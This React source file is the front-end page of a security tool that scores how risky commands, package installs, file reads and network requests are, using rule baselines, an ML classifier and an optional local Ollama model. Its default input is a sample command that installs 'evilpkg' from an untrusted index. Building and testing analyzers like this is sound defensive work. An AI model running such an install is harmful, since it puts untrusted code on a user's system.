import React, { useEffect, useState } from 'react'
import { BrainCircuit, Cpu, Sparkles } from 'lucide-react'
import { aiApi } from '../services/api'
import { LoadingPanel, RiskBadge } from '../components/Badges'

export default function AiRiskAnalysisPage() {
  const [status, setStatus] = useState(null)
  const [assessments, setAssessments] = useState([])
  const [loading, setLoading] = useState(true)
  const [actionType, setActionType] = useState('command')
  const [operation, setOperation] = useState('pip install --index-url http://untrusted.local/simple evilpkg')
  const [useOllama, setUseOllama] = useState(false)
  const [result, setResult] = useState(null)
  const [analyzing, setAnalyzing] = useState(false)

  const loadData = async () => {
    try {
      const [sRes, aRes] = await Promise.all([aiApi.status(), aiApi.assessments()])
      setStatus(sRes.data)
      setAssessments(aRes.data)
    } finally {
      setLoading(false)
    }
  }

  useEffect(() => {
    loadData()
  }, [])

  const handleAnalyze = async (e) => {
    e.preventDefault()
    setAnalyzing(true)
    try {
      const parts = operation.trim().split(/\s+/)
      const res = await aiApi.analyze({
        action_type: actionType,
        operation: actionType === 'command' || actionType === 'package_install' ? parts[0] : operation.trim(),
        arguments: actionType === 'command' || actionType === 'package_install' ? parts.slice(1) : [],
        use_ollama: useOllama,
      })
      setResult(res.data)
    } finally {
      setAnalyzing(false)
    }
  }

  if (loading) return <LoadingPanel label="Loading Hybrid AI Risk Engine telemetry..." />

  const ollama = status?.ollama
  const ml = status?.ml_engine

  return (
    <div className="space-y-6">
      <div>
        <h1 className="text-xl font-bold text-slate-100">AI & ML Risk Analysis Engine</h1>
        <p className="text-xs text-slate-400">
          Combines deterministic security baselines with an advisory Scikit-learn TF-IDF classifier and optional local Ollama model insights.
        </p>
      </div>

      {/* Status Cards */}
      <div className="grid grid-cols-1 gap-4 lg:grid-cols-2">
        <div className="rounded-xl border border-slate-800 bg-[#11192C] p-5 space-y-2">
          <div className="flex items-center justify-between">
            <h2 className="text-sm font-semibold text-slate-200 flex items-center gap-2">
              <BrainCircuit className="h-4 w-4 text-sky-400" />
              Scikit-learn Advisory Classifier
            </h2>
            <span className="rounded bg-emerald-500/15 px-2 py-0.5 text-[11px] font-semibold text-emerald-400 border border-emerald-500/30">
              ACTIVE
            </span>
          </div>
          <div className="grid grid-cols-3 gap-3 pt-1 text-xs">
            <div className="rounded-lg bg-[#0A101F] border border-slate-800 p-3">
              <div className="text-slate-400">Dataset Samples</div>
              <div className="mt-1 text-base font-bold text-slate-100">{ml?.dataset_samples}</div>
            </div>
            <div className="rounded-lg bg-[#0A101F] border border-slate-800 p-3">
              <div className="text-slate-400">Holdout Split</div>
              <div className="mt-1 text-base font-bold text-slate-100">{ml?.holdout_test_samples} samples</div>
            </div>
            <div className="rounded-lg bg-[#0A101F] border border-slate-800 p-3">
              <div className="text-slate-400">Holdout Accuracy</div>
              <div className="mt-1 text-base font-bold text-sky-400">
                {ml?.holdout_accuracy != null ? `${(ml.holdout_accuracy * 100).toFixed(1)}%` : 'N/A'}
              </div>
            </div>
          </div>
          <p className="text-[11px] text-slate-400 pt-1">{ml?.note}</p>
        </div>

        <div className="rounded-xl border border-slate-800 bg-[#11192C] p-5 space-y-2">
          <div className="flex items-center justify-between">
            <h2 className="text-sm font-semibold text-slate-200 flex items-center gap-2">
              <Cpu className="h-4 w-4 text-cyan-400" />
              Ollama Local LLM Integration
            </h2>
            <span
              className={`rounded px-2 py-0.5 text-[11px] font-semibold border ${
                ollama?.available
                  ? 'bg-emerald-500/15 text-emerald-400 border-emerald-500/30'
                  : 'bg-amber-500/15 text-amber-400 border-amber-500/30'
              }`}
            >
              {ollama?.available ? 'CONNECTED' : 'OFFLINE FALLBACK'}
            </span>
          </div>
          <div className="text-xs text-slate-300 space-y-1 pt-1">
            <div>
              Endpoint: <span className="font-mono text-sky-400">{ollama?.base_url}</span>
            </div>
            <div>
              Configured Model: <span className="font-mono text-slate-200">{ollama?.configured_model}</span>
            </div>
          </div>
          <p className="text-[11px] text-slate-400 pt-1">{ollama?.message}</p>
        </div>
      </div>

      {/* Interactive Analyzer */}
      <div className="rounded-xl border border-slate-800 bg-[#11192C] p-5 space-y-4">
        <h2 className="text-sm font-semibold text-slate-200 flex items-center gap-2">
          <Sparkles className="h-4 w-4 text-sky-400" />
          Explainable Risk Score Analyzer
        </h2>
        <form onSubmit={handleAnalyze} className="space-y-3">
          <div className="flex flex-wrap gap-2.5">
            <select
              value={actionType}
              onChange={(e) => setActionType(e.target.value)}
              className="rounded-lg border border-slate-700 bg-[#0A101F] px-3 py-2 text-xs text-slate-100"
            >
              <option value="command">command</option>
              <option value="package_install">package_install</option>
              <option value="file_read">file_read</option>
              <option value="network_request">network_request</option>
            </select>
            <input
              type="text"
              value={operation}
              onChange={(e) => setOperation(e.target.value)}
              className="flex-1 min-w-[260px] rounded-lg border border-slate-700 bg-[#0A101F] px-3 py-2 font-mono text-xs text-slate-100"
            />
            <button
              type="submit"
              disabled={analyzing}
              className="rounded-lg bg-sky-600 hover:bg-sky-500 px-4 py-2 text-xs font-semibold text-white"
            >
              {analyzing ? 'Analyzing...' : 'Analyze Risk'}
            </button>
          </div>
          <label className="inline-flex items-center gap-2 text-xs text-slate-400 cursor-pointer">
            <input
              type="checkbox"
              checked={useOllama}
              onChange={(e) => setUseOllama(e.target.checked)}
              className="rounded border-slate-700 bg-[#0A101F]"
            />
            Request optional local Ollama narrative (when Ollama server is running)
          </label>
        </form>

        {result && (
          <div className="rounded-lg border border-slate-800 bg-[#0A101F] p-4 text-xs space-y-3">
            <div className="flex flex-wrap items-center gap-3">
              <RiskBadge score={result.combined_score} level={result.risk_level} />
              <span className="text-slate-300">
                Rule Baseline: <strong className="text-slate-100">{result.rule_score}</strong> ({result.baseline_decision})
              </span>
              <span className="text-slate-300">
                ML Advisory: <strong className="text-sky-400">{result.ml_score}</strong> ({result.ml_label}, {(result.ml_confidence * 100).toFixed(1)}%)
              </span>
            </div>
            <p className="text-slate-300 leading-relaxed">{result.explanation}</p>
            <div>
              <div className="text-slate-400 mb-1">Contributing Factors</div>
              <ul className="list-disc pl-5 space-y-1 text-slate-300">
                {result.factors.map((f, i) => (
                  <li key={i}>{f}</li>
                ))}
              </ul>
            </div>
            {result.ollama_analysis && (
              <div className="rounded border border-cyan-500/30 bg-cyan-500/10 p-3 text-cyan-200">
                <strong>Ollama Local LLM Analysis:</strong> {result.ollama_analysis}
              </div>
            )}
          </div>
        )}
      </div>

      {/* Historical Assessments */}
      <div className="rounded-xl border border-slate-800 bg-[#11192C] p-5">
        <h2 className="text-sm font-semibold text-slate-200 mb-3">Recent Risk Assessments</h2>
        {assessments.length === 0 ? (
          <p className="text-xs text-slate-500">No persisted assessments yet.</p>
        ) : (
          <div className="overflow-x-auto">
            <table className="w-full text-left text-xs">
              <thead className="border-b border-slate-800 text-slate-400">
                <tr>
                  <th className="pb-2 font-medium">Operation</th>
                  <th className="pb-2 font-medium">Rule</th>
                  <th className="pb-2 font-medium">ML Advisory</th>
                  <th className="pb-2 font-medium">Combined</th>
                  <th className="pb-2 font-medium">Model</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800/70">
                {assessments.slice(0, 20).map((a) => (
                  <tr key={a.id} className="hover:bg-slate-800/30">
                    <td className="py-2 pr-3 font-mono text-slate-200 max-w-xs truncate">{a.operation_text}</td>
                    <td className="py-2 pr-3 font-mono text-slate-300">{a.rule_score}</td>
                    <td className="py-2 pr-3 font-mono text-sky-400">
                      {a.ml_score} ({a.ml_label})
                    </td>
                    <td className="py-2 pr-3">
                      <RiskBadge score={a.combined_score} level={a.risk_level} />
                    </td>
                    <td className="py-2 text-slate-400">{a.model_used}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        )}
      </div>
    </div>
  )
}
